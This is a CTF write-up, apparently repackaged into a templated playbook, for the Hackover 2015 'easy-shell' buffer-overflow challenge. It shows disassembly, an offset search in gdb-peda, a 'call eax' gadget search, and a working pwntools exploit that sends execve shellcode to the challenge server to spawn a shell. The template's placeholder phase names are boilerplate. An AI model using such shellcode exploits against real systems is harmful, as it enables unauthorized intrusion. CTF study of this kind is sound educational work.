# easy-shell (pwn-75)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-50F439B519DD53AE`
> Repository: ByteBandits/writeups
> Original path: hackover-ctf-2015/pwn/easy-shell/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/hackover-ctf-2015/pwn/easy-shell/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Hackover CTF 2015
**Difficulty:** 

## Description

Public hackover ctf 2015 write-up for easy-shell (pwn-75).

## Concept

Reproduce the documented solution for easy-shell (pwn-75) and recover the flag.

## Objective

Reproduce the documented solution for easy-shell (pwn-75) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/4 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, objdump, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file easy_shell
easy_shell: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=db8c496a9a78e4d2b5088ef340c422f757888559, not stripped

./easy_shell

        .-"; ! ;"-.
      .'!  : | :  !`.
     /\  ! : ! : !  /\
    /\ |  ! :|: !  | /\
   (  \ \ ; :!: ; / /  )
  ( `. \ | !:|:! | / .' )
  (`. \ \ \!:|:!/ / / .')
   \ `.`.\ |!|! |/,'.' /
    `._`.\\\!!!// .'_.'
       `.`.\\|//.'.'
        |`._`n'_.'|
        "----^----">>

nom nom, shell> AAAA
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
0x080484d6 :	lea    ecx,[esp+0x4]
   0x080484da :	and    esp,0xfffffff0
   0x080484dd :	push   DWORD PTR [ecx-0x4]
   0x080484e0 :	push   ebp
   0x080484e1 :	mov    ebp,esp
   0x080484e3 :	push   ecx
=> 0x080484e4 :	sub    esp,0x4
   0x080484e7 :	call   0x804847b 
   0x080484ec :	mov    eax,0x2a
   0x080484f1 :	add    esp,0x4
   0x080484f4 :	pop    ecx
   0x080484f5 :	pop    ebp
   0x080484f6 :	lea    esp,[ecx-0x4]
   0x080484f9 :	ret

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
0x0804847b :	push   ebp
   0x0804847c :	mov    ebp,esp
   0x0804847e :	sub    esp,0x38
   0x08048481 :	mov    eax,ds:0x80498ec
   0x08048486 :	sub    esp,0xc
   0x08048489 :	push   eax
   0x0804848a :	call   0x8048330 
   0x0804848f :	add    esp,0x10
   0x08048492 :	mov    eax,ds:0x80498f0
   0x08048497 :	sub    esp,0xc
   0x0804849a :	push   eax
   0x0804849b :	call   0x8048340 
   0x080484a0 :	add    esp,0x10
   0x080484a3 :	sub    esp,0xc
   0x080484a6 :	push   0x804869a
   0x080484ab :	call   0x8048330 
   0x080484b0 :	add    esp,0x10
   0x080484b3 :	mov    eax,ds:0x80498f0
   0x080484b8 :	sub    esp,0xc
   0x080484bb :	push   eax
   0x080484bc :	call   0x8048340 
   0x080484c1 :	add    esp,0x10
   0x080484c4 :	sub    esp,0xc
   0x080484c7 :	lea    eax,[ebp-0x32]
   0x080484ca :	push   eax
   0x080484cb :	call   0x8048350 
   0x080484d0 :	add    esp,0x10
   0x080484d3 :	nop
   0x080484d4 :	leave  
   0x080484d5 :	ret

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
gdb-peda$ checksec
CANARY    : disabled
FORTIFY   : disabled
NX        : disabled
PIE       : disabled
RELRO     : disabled
gdb-peda$ pattern_create 100
'AAA%AAsAABAA$AAnAACAA-AA(AADAA;AA)AAEAAaAA0AAFAAbAA1AAGAAcAA2AAHAAdAA3AAIAAeAA4AAJAAfAA5AAKAAgAA6AAL'
gdb-peda$ b *0x080484d5
Breakpoint 2 at 0x80484d5
gdb-peda$ c
Continuing.

        .-"; ! ;"-.
      .'!  : | :  !`.
     /\  ! : ! : !  /\
    /\ |  ! :|: !  | /\
   (  \ \ ; :!: ; / /  )
  ( `. \ | !:|:! | / .' )
  (`. \ \ \!:|:!/ / / .')
   \ `.`.\ |!|! |/,'.' /
    `._`.\\\!!!// .'_.'
       `.`.\\|//.'.'
        |`._`n'_.'|
        "----^----">>

nom nom, shell> AAA%AAsAABAA$AAnAACAA-AA(AADAA;AA)AAEAAaAA0AAFAAbAA1AAGAAcAA2AAHAAdAA3AAIAAeAA4AAJAAfAA5AAKAAgAA6AAL
gdb-peda$ pattern_search
Registers contain pattern buffer:
EIP+0 found at offset: 54
EBP+0 found at offset: 50
Registers point to pattern buffer:
[EAX] --> offset 0 - size ~100
[ESP] --> offset 58 - size ~42
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
ROPgadget --binary easy_shell | grep 'call eax'
0x080483dd : adc al, 0x68 ; lock cwde ; add al, 8 ; call eax
0x080483e1 : add al, 8 ; call eax
0x080483e3 : call eax
0x080483e0 : cwde ; add al, 8 ; call eax
0x080483dc : in al, dx ; adc al, 0x68 ; lock cwde ; add al, 8 ; call eax
0x080483da : in eax, -0x7d ; in al, dx ; adc al, 0x68 ; lock cwde ; add al, 8 ; call eax
0x080483df : lock cwde ; add al, 8 ; call eax
0x080483de : push 0x80498f0 ; call eax
0x080483db : sub esp, 0x14 ; push 0x80498f0 ; call eax
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
from pwn import *
s=remote('easy-shell.hackover.h4q.it',1337)
for _ in range(10):
	print s.recvline(timeout=5)
addr=p32(0x080483e3)
payload="\x90"*(54-36)+"\x83\xec\x7f\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x89\xe2\x53\x89\xe1\x04\x05\x04\x06\xcd\x80\xb0\x01\x31\xdb\xcd\x80"
s.send(payload+addr)
s.interactive()
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `hackover-ctf-2015/pwn/easy-shell/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/hackover-ctf-2015/pwn/easy-shell/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
